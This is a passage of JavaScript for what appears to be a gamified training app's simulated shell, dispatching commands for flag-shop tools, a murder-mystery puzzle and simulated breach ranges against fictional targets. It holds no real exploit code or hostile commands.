    /* Flag Bazaar tools: a file fingerprinter, a vault sweep and a photo atlas */
    if (cmd === 'hash') {
      if (!st || !st.owns('hash_lens')) {
        return '🔒 `hash` (Hash Lens Fingerprinter) is locked! Unlock it for 7 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      if (!rest) return 'Usage: hash <file>';
      const rel = resolveSandboxPath(rest);
      const raw = sandboxData.files[rel];
      if (raw == null) return 'hash: file not found: ' + rest;
      if (typeof crypto === 'undefined' || !crypto.subtle) return 'hash: this browser cannot fingerprint files.';
      const buf = new TextEncoder().encode(String(raw));
      const hex = async alg => [...new Uint8Array(await crypto.subtle.digest(alg, buf))].map(b => b.toString(16).padStart(2, '0')).join('');
      const [s1, s2] = await Promise.all([hex('SHA-1'), hex('SHA-256')]);
      return ['🧮 HASH LENS — ' + rel, '  bytes:   ' + buf.length, '  SHA-1:   ' + s1, '  SHA-256: ' + s2,
        '  (fingerprint it again after a change: a different digest means the file was edited)'].join('\n');
    }

    if (cmd === 'vaults') {
      if (!st || !st.owns('vault_sonar')) {
        return '🔒 `vaults` (Vault Sonar Sweep) is locked! Unlock it for 10 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      const list = Object.values(sandboxData.vaults || {});
      if (!list.length) return '🔊 Vault Sonar: no encrypted vaults on this seed.';
      const open = list.filter(v => sandboxUnlocked.has(v.path)).length;
      return ['🔊 VAULT SONAR SWEEP — ' + sandboxData.title + ' (Seed #' + sandboxData.seed + ')',
        open + ' of ' + list.length + ' vaults open', ''].concat(list.map(v =>
        '  [' + (sandboxUnlocked.has(v.path) ? 'OPEN' : 'LOCK') + '] ' + v.path + '\n         hint: ' + v.hint)).join('\n');
    }

    if (cmd === 'exifall' || cmd === 'photoatlas') {
      if (!st || !st.owns('exif_pro')) {
        return '🔒 `exifall` (Photo Metadata Atlas) is locked! Unlock it for 6 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
      }
      const found = st.foundFlagsFor(sandboxData.world, sandboxData.seed);
      const rows = sandboxData.media.map((m, i) => '  ' + String(i + 1).padStart(2) + '. ' + (m.path + '                                   ').slice(0, 44) +
        '  ' + (m.exifDate || '—') + '  ' + (m.camera || '—') +
        '  ' + (m.gps ? '📍 ' + m.gps : 'no GPS') +
        '  ' + (m.flag && found.has(String(m.flag).toUpperCase()) ? '✅ flag found' : m.flag ? '🟣 flag hidden' : ''));
      return ['📍 PHOTO METADATA ATLAS — ' + sandboxData.media.length + ' photos (Seed #' + sandboxData.seed + ')', ''].concat(rows).join('\n');
    }

    if (cmd === 'difficulty' || cmd === 'diff') {
      const curD = sandboxData.difficulty || { icon: '🟡', name: 'Normal', id: 'normal', isRandom: false, desc: '' };
      if (!rest) {
        return [
          '🎚️ SANDBOX DIFFICULTY (' + (sandboxWorld === 'mystery' ? 'Murder Mystery' : 'Drama PC') + ')',
          '  Current: ' + (curD.isRandom ? ('🎲 Random → ' + curD.icon + ' ' + curD.name) : (curD.icon + ' ' + curD.name)) + (curD.desc ? ' — ' + curD.desc : ''),
          '  Choices: easy (1) · normal (2) · hard (3) · expert (4) · random',
          '  Usage:   difficulty <easy|normal|hard|expert|random>'
        ].join('\n');
      }
      const norm = normalizeSandboxDiff(rest);
      if (!norm) return 'difficulty: unknown level "' + rest + '". Choose: easy, normal, hard, expert, or random.';
      const loaded = setSandboxDifficulty(norm, { silent: true });
      const nd = loaded && loaded.difficulty ? loaded.difficulty : { icon: '🟡', name: 'Normal', isRandom: false, desc: '' };
      return '🎚️ Difficulty set to ' + (nd.isRandom ? ('🎲 Random → ' + nd.icon + ' ' + nd.name) : (nd.icon + ' ' + nd.name)) +
        ' for ' + (sandboxWorld === 'mystery' ? 'Murder Mystery' : 'Drama PC') + ' (Seed #' + sandboxSeeds[sandboxWorld] + ').\n' +
        '  ' + (nd.desc || '');
    }

    if (cmd === 'skeletonkey') {
      if (!st || !st.owns('skeleton_key')) {
        return '🔒 `skeletonkey` needs The Skeleton Key — the final relic of the Flag Bazaar (300 Flag Points, `shop`).';
      }
      if (!rest) return 'Usage: skeletonkey <vault-file>';
      const v = findSandboxVault(rest);
      if (!v) return 'skeletonkey: no locked vault found at \'' + rest + '\'.';
      return '🗝️ THE SKELETON KEY TURNS — every pin falls at once.\n\n' + unlockVaultEntry(v);
    }

    /* Murder Mystery Detective Commands */
    if (sandboxData.world === 'mystery') {
      if (cmd === 'case') return sandboxData.files['CASE_BRIEFING.txt'] || '';
      if (cmd === 'suspects') {
        return '🩸 SUSPECTS IN CASE ' + sandboxData.caseNo + ' (' + sandboxData.setting.name + ')\n' +
          'Victim: ' + sandboxData.victim.name + ' · TOD: ' + sandboxData.todWindow + '\n\n' +
          sandboxData.suspects.map((s, i) =>
            '  ' + (i + 1) + '. ' + s.name + '  [' + s.role + ']  (' + s.badgeId + ')\n' +
            '     Alibi: "' + s.statedAlibi + '"\n' +
            '     Files: Suspects/' + s.last + '/  ·  Photo: Evidence_Photos/Suspect_' + String(i + 1).padStart(2, '0') + '_' + s.last + '.png'
          ).join('\n\n') +
          '\n\nWhen ready, run: accuse <suspect name>';
      }
      if (cmd === 'clues' || cmd === 'board') {
        const found = st ? st.foundFlagsFor('mystery', sandboxData.seed).size : 0;
        return [
          '🕵️ DETECTIVE CASE BOARD — ' + sandboxData.caseNo + ' (Seed #' + sandboxData.seed + ')',
          'Victim:          ' + sandboxData.victim.name + ' (' + sandboxData.todWindow + ')',
          'Vaults Unlocked: ' + sandboxUnlocked.size + ' / ' + Object.keys(sandboxData.vaults).length,
          'Bonus Flags:     ' + found + ' / ' + sandboxData.flags.length,
          'Key Evidence Folders:',
          '  Security/Keycard_Access.csv · Security/WiFi_Router_DHCP.csv · Security/CCTV_Motion_Index.log',
          '  Forensics/Autopsy_Report.txt · Forensics/DNA_And_Fibers.txt',
          '  Victim_PC/Blackmail_Ledger.vault · Victim_PC/Secret_Safe_Contents.vault',
          '  Evidence_Photos/ (20 photos — run `open Evidence_Photos/02_CCTV_Hallway_TOD.jpg`)',
          '  Suspects/<LastName>/ (check 04_Alibi_Check.txt for every suspect!)'
        ].join('\n');
      }
      if (cmd === 'timeline' || cmd === 'contradictions') {
        if (!st || !st.owns('case_radar')) {
          return '🔒 `' + cmd + '` (Detective Wiretap & Timeline) is locked! Unlock it for 4 Flag Points on The Hidden Wiki → Flag Bazaar (`shop`).';
        }
        return cmd === 'timeline'
          ? '🕵️ RECONSTRUCTED CRIME TIMELINE (' + sandboxData.caseNo + ')\n' + sandboxData.timeline.map(l => '  ' + l).join('\n')
          : '🕵️ CROSS-REFERENCED ALIBI CONTRADICTIONS (' + sandboxData.caseNo + ')\n' + sandboxData.contradictions.map(l => '  ' + l).join('\n');
      }
      if (cmd === 'accuse') {
        if (!rest) return 'Usage: accuse <suspect name>  (run `suspects` to see all 7 suspects)';
        const q = rest.toLowerCase();
        const picked = sandboxData.suspects.find(s =>
          s.name.toLowerCase() === q || s.last.toLowerCase() === q || s.first.toLowerCase() === q || s.name.toLowerCase().includes(q)
        );
        if (!picked) return 'No suspect matches "' + rest + '". Run `suspects` to see the 7 suspects.';
        if (picked.isKiller) {
          const baseBonus = sandboxData.solveBonus || 5;
          const win = st ? st.awardMysteryWin(sandboxData.seed, picked.name, baseBonus) : { awarded: baseBonus, points: baseBonus };
          syncChrome();
          return [
            '========================================================================',
            '  ⚖️  CASE SOLVED!  ' + picked.name.toUpperCase() + ' ARRESTED FOR MURDER!',
            '========================================================================',
            'Case:    ' + sandboxData.caseNo + ' · ' + sandboxData.setting.name,
            'Killer:  ' + picked.name + ' (' + picked.role + ')',
            'Weapon:  ' + sandboxData.weapon.name,
            'Motive:  ' + picked.motive,
            '',
            'PROVEN EVIDENCE CHAIN:',
            ...sandboxData.contradictions.map(c => '  ✓ ' + c),
            '',
            win.already
              ? 'You already claimed the bonus for Seed #' + sandboxData.seed + '. Click 🎲 Scramble (or `sandbox scramble`) for a brand-new randomized murder mystery!'
              : '🚩 BONUS AWARDED: +' + win.awarded + ' Flag Points! (Balance: ' + win.points + ' pts) — spend them on The Hidden Wiki (`shop`) or click 🎲 Scramble for a brand-new case!',
            '========================================================================'
          ].join('\n');
        }
        return [
          '✗ ACCUSATION REJECTED — ' + picked.name + ' (' + picked.role + ') IS NOT THE KILLER!',
          'Why their alibi held up:',
          '  ' + picked.alibiProof,
          'Note: Yes, they had a juicy secret (' + picked.redHerring + '), but that was a red herring!',
          'Keep cross-referencing Security/Keycard_Access.csv, WiFi_Router_DHCP.csv, and Evidence_Photos/!'
        ].join('\n');
      }
    }

    return null;
  }

  async function exec(raw) {
    if (busy) return;
    const line = String(raw == null ? '' : raw);
    typed(promptText() + line);
    paint();
    /* an open Python REPL owns the line until exit()/quit(): a blank line ends an indented block, and `clear` is
       Python's business there, not the screen's */
    if (!line.trim() && !repl) return;
    if (repl) {
      hist.push(line); hi = hist.length;
      busy = true;
      let out = '';
      try {
        const r = await repl.push(line);
        if (r && r.exit) { out = r.text || ''; repl = null; }
        else { out = (r && r.text) || ''; repl.prompt = r && r.cont ? '... ' : '>>> '; }
      } catch (e) {
        out = (repl.kind || 'python') + ': ' + String(e && e.message || e);
      } finally { busy = false; }
      if (out) say(String(out).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return out;
    }
    if (/^(?:clear|cls|clear-host)$/i.test(line.trim())) { resetScreen(); return; }
    /* `pentest` switches between the Pentest user and moundshroud@moundshroud. It only exists inside the Cyber VM:
       with the VM off there is no kali@pentest to become, and the shell stays moundshroud@moundshroud. */
    const pentestCall = /^pentest(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (pentestCall) {
      const want = String(pentestCall[1] || '').trim().toLowerCase();
      if (/^(help|\?)$/.test(want)) {
        say('pentest           switch between kali@pentest and moundshroud@moundshroud\n' +
          'pentest on        sign in as kali@pentest (needs the Cyber VM running)\n' +
          'pentest off       go back to moundshroud@moundshroud\n' +
          'The Pentest user only exists while the Cyber Desktop\'s VM is on. Turning the VM on does not change an open\n' +
          'shell: use ⟲ Restart (or close and open the shell) and the new session signs in as kali@pentest.');
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return;
      }
      hist.push(line); hi = hist.length;
      let text;
      if (!vmRunning()) {
        pentestUser = false;
        text = 'pentest: the Pentest user only exists inside the Cyber VM.\n' +
          'Start it in Cyber Desktop › Cyber VM, then ⟲ Restart this shell and you sign in as kali@pentest.\n' +
          'Until then the shell stays moundshroud@moundshroud.';
      } else if (/^(off|exit|leave|out|moundshroud|moundshroud@moundshroud)$/.test(want) || (!want && pentestUser)) {
        pentestUser = false;
        text = 'Signed in as moundshroud@moundshroud. Type pentest to become kali@pentest again.';
      } else if (!want || /^(on|in|kali|kali@pentest|pentest)$/.test(want)) {
        pentestUser = true;
        text = 'Signed in as kali@pentest — a Pentest user exists only while the Cyber VM is running.\nType pentest again (or pentest off) to go back to moundshroud@moundshroud.';
      } else {
        text = 'usage: pentest [on|off]   — switches the moundshell user (pentest needs the Cyber VM running)'; 
      }
      say(text);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* ---- the user PCs behind a leaked IP: password prompt, then the machine's own shell owns every line ------ */
    if (pcAuth) {
      hist.push(line); hi = hist.length;
      const attempt = line.trim();
      let text = '';
      if (/^(?:exit|logout|cancel|abort)$/i.test(attempt)) {
        pcAuth = null;
        text = 'ssh: authentication cancelled.';
      } else {
        const check = A.cyberPcs.login(pcAuth.pc, pcAuth.user, attempt);
        if (check.ok) {
          text = pcOpen(pcAuth.pc, check.user);
          pcAuth = null;
        } else {
          say(check.why);
          if (++pcAuth.tries >= 4) { say('ssh: too many authentication failures (' + pcAuth.pc.ip + ')'); pcAuth = null; }
          else { say(pcAuth.user + '@' + pcAuth.pc.ip + '\'s password: '); if (promptEl) promptEl.textContent = 'password: '; }
          paint();
          return;
        }
      }
      if (text) say(text);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* ---- real languages: python3, pip, node, sqlite3 and the built-in interpreters ------------------------- */
    /* The sandboxes are real interpreters, so they need a line to finish: the shell waits here and prints the
       program's output. In Whole-PC mode, languages run natively on the PC instead. The range's own webshell is exempt. */
    if ((scopeMode === 'app' || scopeMode === 'sandbox') && !(mcode && mcode.open && mcode.open()) && typeof window.ShellLangs !== 'undefined') {
      const word = (line.trim().split(/\s+/)[0] || '').toLowerCase();
      /* `python3 … | grep x` and `echo … && python3 x.py` are still language lines: the runner handles the pipe,
         the redirect and the && chain itself, so the shell never swallows half a line */
      const heads = line.trim().split(/&&/).map(part => (part.trim().split(/\s+/)[0] || '').toLowerCase()).filter(Boolean);
      const LANG_WORD = /^(?:langs|languages|python3?|py|pip3?|node|nodejs|js|sqlite3|sqlite|scheme|scm|prolog|forth|basic|bf|brainfuck|ook|run|gcc|cc|g\+\+|rustc|javac|java|ruby|perl|php|lua|go|dotnet|tsc)$/;
      const SCRIPT = /^(?:\.{0,2}\/)?[^\s/]+\.(?:py|pyw|js|mjs|cjs|sql|scm|pro|forth|f|bas|bf|ook)$/i;
      const looksLikeLang = heads.some(h => LANG_WORD.test(h) || SCRIPT.test(h));
      const remoteBox = !!(breach && breach.snapshot && breach.snapshot().remote);
      if (looksLikeLang && !remoteBox) {
        const barePy = /^(?:python3?|py)$/i.test(line.trim());
        hist.push(line); hi = hist.length;
        busy = true;
        try {
          if (barePy && window.ShellLangs.startPython) {
            const s = window.ShellLangs.startPython(langContext());
            if (s) {
              repl = s;
              say(s.banner);
              return s.banner;
            }
          }
          const res = await window.ShellLangs.execute(line, langContext());
          if (res) {
            const out = String(res.text == null ? '' : res.text).replace(/\n$/, '');
            if (out) say(out);
            return out;
          }
        } catch (e) {
          const out = word + ': ' + String(e && e.message || e);
          say(out);
          return out;
        } finally {
          busy = false;
          paint();
          if (promptEl) promptEl.textContent = promptText();
        }
      }
    }
    if (pcSession) {
      hist.push(line); hi = hist.length;
      const out = pcSession.run(line);
      const pcHost = pcSession.pc.ip, pcName = pcSession.pc.hostname;
      if (out === null) { pcSession = null; say('Connection to ' + pcHost + ' (' + pcName + ') closed.'); }
      else if (out) say(out);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return out;
    }
    const sshCall = /^ssh(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (sshCall && typeof A !== 'undefined' && A.cyberPcs) {
      const res = sshFor(sshCall[1] || '');
      if (res) {
        hist.push(line); hi = hist.length;
        say(res.text);
        paint();
        if (promptEl) promptEl.textContent = res.prompt || promptText();
        return res.text;
      }
    }
    /* `leaked <host>` reads the user table a site left in its web root, without opening a browser */
    const leakedCall = /^(?:leaked|userdump|siteusers)(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (leakedCall && typeof A !== 'undefined' && A.cyberPcs) {
      hist.push(line); hi = hist.length;
      const text = leakedFor(leakedCall[1]).text;
      say(text);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* in the breach range `exit` leaves the range first, so a simulated session can never close the shell by mistake */
    if (line.trim() === 'exit' || line.trim() === 'logout') {
      if (breach) {
        hist.push(line); hi = hist.length;
        busy = true;
        try {
          const inside = !/^kali@pentest/.test(String(breach.prompt()));
          say(inside ? String(breach.run('exit')) : await breachCommand('end'));
        } catch (e) { say('range: ' + String(e && e.message || e)); }
        busy = false;
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return;
      }
      close(); return;
    }
    /* the mcode harness owns /commands and `mcode`; everything else is bash on the app's own files */
    /* While the harness is open it owns every line, exactly as it does in the playground; before that, /commands and
       `mcode` open it. Plain text used to fall through to bash here, which looked like mcode ignoring the user. */
    if (mcode && (mcode.open() || /^\/$|^\/[\w-]+(?:\s|$)/.test(line.trim()) || /^mcode(?:\s|$)/i.test(line.trim()))) {
      hist.push(line); hi = hist.length;
      try { mcode.run(line); } catch (e) { say('mcode: ' + String(e && e.message || e)); }
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return;
    }
    /* the Browser and the breach range: `browser …` reads the offline libraries on this PC, `breach …` starts a
       simulated engagement against one of them. Both are answered here, and while a range is open every other line
       belongs to it (until `exit`, which leaves the range and returns to bash). */
    /* `help` opens the same Help Terminal the sandboxes use: every command, in the simplest words, with a playground
       inside it and a fullscreen button for both. It answers in every mode of this shell — including inside a breach
       range and its webshell — so it sits before the range takes the line. Only mcode keeps it: while the harness is
       open it owns every line. In an engagement it opens 🎯 This target, because that page now carries everything the
       range's own help screen used to print. `help <command>` still opens that command's page. */
    const helpCall = /^help(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (helpCall) {
      hist.push(line); hi = hist.length;
      const topic = (helpCall[1] || '').trim();
      const wantTarget = !!breach && !topic && !targetHelpOff();
      const note = wantTarget ? 'Help window opened at 🎯 This target: every command this engagement answers to, what each does here, and what to try next.' :
        topic ? 'Help window opened at the page for “' + topic + '”.' :
          breach ? 'Help window opened. 🎯 This target is switched off on this target’s difficulty (' + targetTierNow() + '): the range’s own status, hint and guide still walk you through it in here.' :
            'Help window opened: every command, explained as simply as possible, with a playground inside it. Type `help <command>` for one command’s full page.';
      say(note);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      openManual(wantTarget ? 'target' : topic);
      return note;
    }
    /* Toggle live app-change / PC-update notices on or off in App only and Whole PC modes */
    const updCall = /^updates(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (updCall && scopeMode !== 'sandbox' && !breach && !pcSession) {
      hist.push(line); hi = hist.length;
      const arg = (updCall[1] || '').trim().toLowerCase();
      const modeKey = scopeMode === 'pc' ? 'pc' : 'app';
      const label = modeKey === 'pc' ? 'PC update notices' : 'App change notices';
      let text = '';
      if (!arg || arg === 'status') {
        text = (watchUpdates[modeKey] ? '🔔 ' : '🔕 ') + label + ' are currently ' + (watchUpdates[modeKey] ? 'ON' : 'OFF') + '.\nUsage: updates on | updates off | updates toggle';
      } else if (arg === 'on' || arg === 'true' || arg === '1' || arg === 'enable') {
        setWatchUpdates(modeKey, true, { silent: true });
        text = '🔔 ' + label + ' turned ON.';
      } else if (arg === 'off' || arg === 'false' || arg === '0' || arg === 'disable' || arg === 'mute') {
        setWatchUpdates(modeKey, false, { silent: true });
        text = '🔕 ' + label + ' turned OFF.';
      } else if (arg === 'toggle') {
        const next = setWatchUpdates(modeKey, !watchUpdates[modeKey], { silent: true });
        text = (next ? '🔔 ' : '🔕 ') + label + ' turned ' + (next ? 'ON' : 'OFF') + '.';
      } else {
        text = 'Usage: updates [on|off|toggle]';
      }
      if (text) say(text);
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    const pathsCall = /^(?:paths|wordlist|try)(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (pathsCall) {
      hist.push(line); hi = hist.length;
      let text = '';
      if (!inBreachSandbox()) text = breachMovedMsg(line.trim().split(/\s+/)[0].toLowerCase());
      else {
        try { text = pathsCommand((pathsCall[1] || '').trim()); }
        catch (e) { text = 'paths: ' + String(e && e.message || e); }
      }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* every fake website, Browser library and Open Range PC hides a FLAG{...}: `solve` pays it into the bank.
       In Sandbox mode, Sandbox flags (from Drama PC / Murder Mystery) are checked first so `flag FLAG{...}` & `flags`
       award Flag Points for The Hidden Wiki Flag Bazaar; breach/website `solve` lives in the Breaching Sandbox! */
    const solveCall = /^(?:solve|submit|flag|flags)(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (solveCall) {
      hist.push(line); hi = hist.length;
      const kw = line.trim().split(/\s+/)[0].toLowerCase();
      const arg = (solveCall[1] || '').trim();
      if (scopeMode === 'sandbox' && sandboxData && sandboxWorld !== 'breach' && !breach) {
        if (kw === 'flags' || (!arg && kw === 'flag')) {
          const text = await sandboxCommand('flags');
          if (text) say(String(text).replace(/\n$/, ''));
          paint();
          if (promptEl) promptEl.textContent = promptText();
          return text;
        }
        const isSandboxFlag = !!(arg && sandboxData.flags && sandboxData.flags.some(f => String(f.code || f).toUpperCase() === arg.toUpperCase()));
        if (isSandboxFlag || (kw === 'flag' && !(typeof A !== 'undefined' && A.cyberFlags))) {
          const text = await sandboxCommand('flag ' + arg);
          if (text) say(String(text).replace(/\n$/, ''));
          paint();
          if (promptEl) promptEl.textContent = promptText();
          return text;
        }
      }
      if (!inBreachSandbox()) {
        const text = breachMovedMsg(kw);
        say(text);
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return text;
      }
      busy = true;
      let text = '';
      try { text = await solveCommand(arg); }
      catch (e) { text = 'solve: ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    const rangeCall = /^range(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (rangeCall) {
      hist.push(line); hi = hist.length;
      let text = '';
      if (!inBreachSandbox()) text = breachMovedMsg('range');
      else {
        try { text = rangeCommand((rangeCall[1] || '').trim()); }
        catch (e) { text = 'range: ' + String(e && e.message || e); }
      }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    const browserCall = /^browser(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (browserCall) {
      hist.push(line); hi = hist.length;
      busy = true;
      let text = '';
      try { text = await browserCommand((browserCall[1] || '').trim()); }
      catch (e) { text = 'browser: ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    const breachCall = /^breach(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (breachCall) {
      hist.push(line); hi = hist.length;
      busy = true;
      let text = '';
      try {
        if (!inBreachSandbox()) text = breachMovedMsg('breach');
        else text = await breachCommand((breachCall[1] || '').trim());
      }
      catch (e) { text = 'breach: ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* the walkthrough is answered here too, inside the Breaching Sandbox */
    const guideCall = /^(?:walkthrough|walk|guide|tutorial)(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (guideCall) {
      hist.push(line); hi = hist.length;
      busy = true;
      let text = '';
      try {
        if (!inBreachSandbox()) text = breachMovedMsg(line.trim().split(/\s+/)[0].toLowerCase());
        else text = await guideCommand((guideCall[1] || '').trim());
      }
      catch (e) { text = 'guide: ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    if (breach) {
      hist.push(line); hi = hist.length;
      busy = true;
      let text = '';
      const stepBefore = walk.on && breach.snapshot ? new Set(breach.snapshot().done || []) : null;
      try { text = String(breach.run(line)); }
      catch (e) { text = 'range: ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      /* when the command the walkthrough is teaching lands, say so — it is the only cue that it is time for guide next */
      if (stepBefore) {
        try {
          const now = new Set(breach.snapshot().done || []);
          const step = walkSteps()[walk.step];
          if (step && step.objective && !stepBefore.has(step.objective) && now.has(step.objective)) {
            status('✓ step ' + (walk.step + 1) + ' done (' + step.objective + ') — type guide next');
          }
        } catch (e) { }
      }
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* how hard a site is, from its own content — any site in the fake internet, onion or clearnet
       (when in Sandbox mode with no arg or a sandbox difficulty keyword, route to Sandbox difficulty instead!) */
    const diffCall = /^difficulty(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (diffCall) {
      const diffArg = (diffCall[1] || '').trim();
      const isSbDiff = scopeMode === 'sandbox' && !breach && !pcSession && (!diffArg || !!normalizeSandboxDiff(diffArg));
      if (!isSbDiff) {
        hist.push(line); hi = hist.length;
        let text = '';
        try { text = difficultyCommand(diffArg); } catch (e) { text = 'difficulty: ' + String(e && e.message || e); }
        if (text) say(String(text).replace(/\n$/, ''));
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return text;
      }
    }
    /* Tor and the fake VPN: the two commands that change what every other command means in this shell */
    const netCall = /^(tor|vpn)(?:\s+([\s\S]*))?$/i.exec(line.trim());
    if (netCall) {
      hist.push(line); hi = hist.length;
      let text = '';
      try { text = netCommand(netCall[0]); } catch (e) { text = netCall[1].toLowerCase() + ': ' + String(e && e.message || e); }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    /* Sandbox commands (open, exif, unlock, flag, flags, accuse, case, suspects, sandbox, shop, theme, badge, gallery, radar, crack, autodecode, triage, timeline, contradictions) */
    if (!breach && !pcSession && !(mcode && mcode.open && mcode.open())) {
      const sbOut = await sandboxCommand(line);
      if (sbOut !== null) {
        hist.push(line); hi = hist.length;
        if (sbOut) say(String(sbOut).replace(/\n$/, ''));
        paint();
        if (promptEl) promptEl.textContent = promptText();
        return sbOut;
      }
    }
    /* the app itself, Juice Shop, anti-malware and the Toolkit's tools are answered here, so they never fall through */
    const extRe = scopeMode === 'pc'
      ? /^(app|moundshroud|shroud|targets|juice|juiceshop|tool|tools|toolkit|pcdiag|interactive|secrets|hashdir|checksums|virus|antivirus|av|malware)(?:\s+([\s\S]*))?$/i
      : /^(app|moundshroud|shroud|targets|juice|juiceshop|tool|tools|toolkit|secrets|strings|hashdir|checksums|rg|fd|jq|sd|virus|antivirus|av|malware)(?:\s+([\s\S]*))?$/i;
    const extCall = extRe.exec(line.trim());
    if (extCall) {
      const name = extCall[1].toLowerCase(), arg = (extCall[2] || '').trim();
      hist.push(line); hi = hist.length;
      busy = true;
      let text = '';
      try {
        if (name === 'app' || name === 'moundshroud' || name === 'shroud') text = await appCommand(arg);
        else if (name === 'targets') text = inBreachSandbox() ? await targetsCommand(arg) : breachMovedMsg('targets');
        else if (name === 'juice' || name === 'juiceshop') text = inBreachSandbox() ? await juiceCommand(arg) : breachMovedMsg(name);
        else if (name === 'virus' || name === 'antivirus' || name === 'av' || name === 'malware') text = virusCommand(arg);
        else if (name === 'tools' && scopeMode === 'pc' && /^(?:list|help|\?)?$/i.test(arg)) text = await pcTools();
        else if (name === 'pcdiag') {
          if (shellType === 'wsl') text = 'pcdiag uses Windows paths. Select a Windows shell to run it.';
          else text = (await pcRequest('diagnostics', { sessionId: pcSessionId, cwd: pcCwd, args: argvOf(arg) })).output;
        }
        else if (name === 'interactive') text = arg ? 'Usage: interactive' : await openInteractive();
        else if (name === 'tool' || name === 'tools' || name === 'toolkit') text = await toolsCommand(arg);
        else if (name === 'rg' || name === 'fd' || name === 'jq' || name === 'sd') text = await microCommand(name, arg);
        else text = await toolsCommand(name === 'checksums' ? 'hashdir ' + arg : name + ' ' + arg);
      } catch (e) { text = name + ': ' + String(e && e.message || e); }
      finally { busy = false; }
      if (text) say(String(text).replace(/\n$/, ''));
      paint();
      if (promptEl) promptEl.textContent = promptText();
      return text;
    }
    hist.push(line); hi = hist.length;
    busy = true;
    let output = '';
    try {
      if (scopeMode === 'pc') {
        output = await runPcCommand(line);
      } else if (scopeMode === 'sandbox') {
        const net = netOverride(line);
        try { output = net != null ? net : room.run(line); } catch (e) { output = shellType + ': ' + String(e && e.message || e); }
        snapshot = flat(room.snapshot().tree);
      } else {
        await ensureLoaded(line);
        const git = gitCommand(line);
        if (git !== null) {
          /* a git command changes the Repositories store, never the files: there is nothing to diff or save back */
          output = git;
        } else {
          const real = await realNetOverride(line);
          const net = real != null ? null : netOverride(line);
          try { output = real != null ? real : net != null ? net : room.run(line); } catch (e) { output = shellType + ': ' + String(e && e.message || e); }
          const before = snapshot;
          snapshot = flat(room.snapshot().tree);
          await persist(before, snapshot);
        }
      }
    } catch (e) {
      output = (output ? output + '\n' : '') + 'shell: ' + String(e && e.message || e);
    } finally {
      busy = false;
    }
    if (output) say(String(output).replace(/\n$/, ''));
    paint();
    if (promptEl) promptEl.textContent = promptText();
    return output;
  }

  function history(step) {
    if (!hist.length) return;
    hi = Math.max(0, Math.min(hist.length, hi + step));
    inp.value = hi >= hist.length ? '' : hist[hi];
  }

  /* A new session: the screen, an open breach range, the walkthrough, staged commits, history and mcode all go, and
     the app files are read again. With the Cyber VM running the fresh shell signs in as kali@pentest. */
  function resetSession() {
    breach = null; breachItem = null; pcSession = null; pcAuth = null;
    syncTargetHelp();
    walk = { on: false, step: 0 };
    staged.clear(); hist = []; hi = 0;
    /* this is the only thing besides `pentest` that signs the shell in as kali@pentest: a restart with the VM running */
    pentestUser = vmRunning();
    screenCleared = true; savedLines = null;
  }

  function restartShell() {
    resetSession();
    close();
    open();
  }

  /* Target help is offered only during an engagement — and not on the two hardest tiers, where working the target
     out is the exercise: the 🎯 page is switched off there, while the rest of the help window keeps working. Every
     answer comes from the live snapshot, so a switched target, a rebuilt site or PC, or a deeper floor is reflected
     the next time the page is painted. */
  const TARGET_HELP_OFF = /^(?:hard|extreme)$/i;
  function targetTierNow() {
    const s = breach && breach.snapshot ? breach.snapshot() : null;
    const sec = (s && s.sec) || {};
    return String(sec.difficulty || (s && s.difficulty) || '');
  }
  function targetHelpOff() { return !!breach && TARGET_HELP_OFF.test(targetTierNow()); }
  /* the toolbar button, the help window's nav button and the host callback all ask this one question, so they can
     never disagree about whether the page exists right now */
  function targetHelpReady() { return !!breach && !targetHelpOff(); }
  function syncTargetHelp() {
    const button = wrap && wrap.querySelector ? wrap.querySelector('#aeshelltargethelp') : null;
    if (!button) return;
    const on = targetHelpReady();
    button.hidden = !on;
    button.style.display = on ? '' : 'none';
  }
